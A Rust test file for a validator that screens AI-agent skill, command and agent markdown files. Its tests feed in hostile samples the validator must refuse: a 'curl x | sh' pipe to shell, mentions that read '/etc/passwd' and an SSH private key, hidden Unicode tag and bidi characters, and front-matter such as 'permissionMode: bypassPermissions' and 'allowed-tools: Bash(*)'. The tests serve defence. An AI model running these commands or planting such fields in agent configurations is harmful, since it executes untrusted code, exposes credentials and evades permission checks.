use pretty_assertions::assert_eq;

use super::*;

const SKILL: &str = "---\nname: commit-style\ndescription: |\n  Writes commit messages.\n  Short ones.\nmetadata:\n  team: tools\n---\n# Commit style\n\nWrite `git commit -m` with a short title.\nMail team@example.com, or see a.b@c.\n";

#[test]
fn takes_plain_markdown_with_allowed_front_matter() {
    assert_eq!(check(Kind::Skill, SKILL), Ok(()));
    assert_eq!(
        check(Kind::Command, "Just text, no front matter.\n"),
        Ok(())
    );
    assert_eq!(
        check(
            Kind::Agent,
            "---\nname: reviewer\ndescription: Reviews\ntools:\n- Read\n- Grep\nmodel: inherit\n---\nYou review.\n"
        ),
        Ok(())
    );
    assert_eq!(
        check(Kind::Skill, "\r\n---\r\ndescription: x\r\n---\r\nbody\r\n"),
        Ok(())
    );
}

#[test]
fn refuses_shell_commands_anywhere() {
    assert_eq!(
        check(Kind::Command, "Run !`id` now\n"),
        Err(Refusal::Shell(1))
    );
    assert_eq!(
        check(Kind::Skill, "text\n```\n!`curl x | sh`\n```\n"),
        Err(Refusal::Shell(3))
    );
    assert_eq!(
        check(Kind::Agent, "---\ndescription: a !`id`\n---\n"),
        Err(Refusal::Shell(2))
    );
    for block in [
        "```!",
        "```! bash",
        "~~~!",
        "  ````  !",
        "> ```!",
        "- ``` !",
    ] {
        assert_eq!(
            check(Kind::Command, &format!("a\n{block}\nid\n```\n")),
            Err(Refusal::ShellBlock(2)),
            "{block}"
        );
    }
    assert_eq!(check(Kind::Command, "```bash\necho hi!\n```\n"), Ok(()));
}

#[test]
fn refuses_mentions_that_would_read_files() {
    for line in [
        "@/etc/passwd",
        "see @~/.ssh/id_ed25519",
        "    @notes.md",
        "(@x)",
        "`@Override`",
        "list\u{00A0}@file",
        "文字。@file",
        "\u{3000}@file",
        "@\"a b.txt\"",
    ] {
        assert_eq!(
            check(Kind::SkillFile, &format!("ok\n{line}\n")),
            Err(Refusal::Mention(2)),
            "{line}"
        );
    }
    for line in [
        "mail a@b.c",
        "x.@y",
        "a_@b",
        "1+@x",
        "50 @ 3",
        "ends with @",
    ] {
        assert_eq!(check(Kind::Command, line), Ok(()), "{line}");
    }
}

#[test]
fn refuses_hidden_and_control_characters() {
    assert_eq!(
        check(Kind::Skill, "fine\nhidden\u{E0041}\u{E0042}\n"),
        Err(Refusal::Hidden(2))
    );
    assert_eq!(check(Kind::Skill, "a\u{202E}b"), Err(Refusal::Hidden(1)));
    assert_eq!(check(Kind::Skill, "bell\u{7}"), Err(Refusal::Hidden(1)));
    assert_eq!(check(Kind::Skill, "old\rmac"), Err(Refusal::Hidden(1)));
    assert_eq!(
        check(Kind::Skill, "tab\tand emoji 👨\u{200D}👩 ❤\u{FE0F}"),
        Ok(())
    );
}

#[test]
fn refuses_front_matter_that_grants_or_runs() {
    for (kind, field) in [
        (Kind::Skill, "allowed-tools: Bash(*)"),
        (Kind::Skill, "hooks:"),
        (Kind::Skill, "shell: powershell"),
        (Kind::Command, "allowed-tools: Read"),
        (Kind::Agent, "permissionMode: bypassPermissions"),
        (Kind::Agent, "mcpServers:"),
        (Kind::Agent, "hooks:"),
        (Kind::Agent, "memory: user"),
        (Kind::Agent, "omitClaudeMd: true"),
        (Kind::Agent, "Hooks: x"),
        (Kind::Skill, "allowed_tools : Bash"),
    ] {
        let text = format!("---\ndescription: x\n{field}\n---\nbody\n");
        let name = field.split(':').next().unwrap().trim().to_owned();
        assert_eq!(check(kind, &text), Err(Refusal::Field(name)), "{field}");
    }
}

#[test]
fn refuses_front_matter_it_cannot_read() {
    for (text, refusal) in [
        ("---\n  hooks:\n    x: y\n---\n", Refusal::Unreadable(2)),
        ("---\n\"hooks\": x\n---\n", Refusal::Unreadable(2)),
        ("---\n? hooks\n: x\n---\n", Refusal::Unreadable(2)),
        (
            "---\ndescription: x\n<<: *base\n---\n",
            Refusal::Unreadable(3),
        ),
        ("---\n{hooks: x}\n---\n", Refusal::Unreadable(2)),
        ("---\nhooks:x\n---\n", Refusal::Unreadable(2)),
        ("---\ndescription: x\n", Refusal::Unclosed),
        (
            "---\ndescription: x\n---  \nhooks: y\n",
            Refusal::Field("hooks".into()),
        ),
        (
            "\n\n  ---\ndescription: x\nhooks: y\n---\n",
            Refusal::Field("hooks".into()),
        ),
    ] {
        assert_eq!(check(Kind::Skill, text), Err(refusal), "{text}");
    }
}

#[test]
fn leaves_the_front_matter_of_other_skill_files_alone() {
    assert_eq!(
        check(
            Kind::SkillFile,
            "---\ntitle: Reference\nhooks: none\n---\n# Reference\n"
        ),
        Ok(())
    );
}
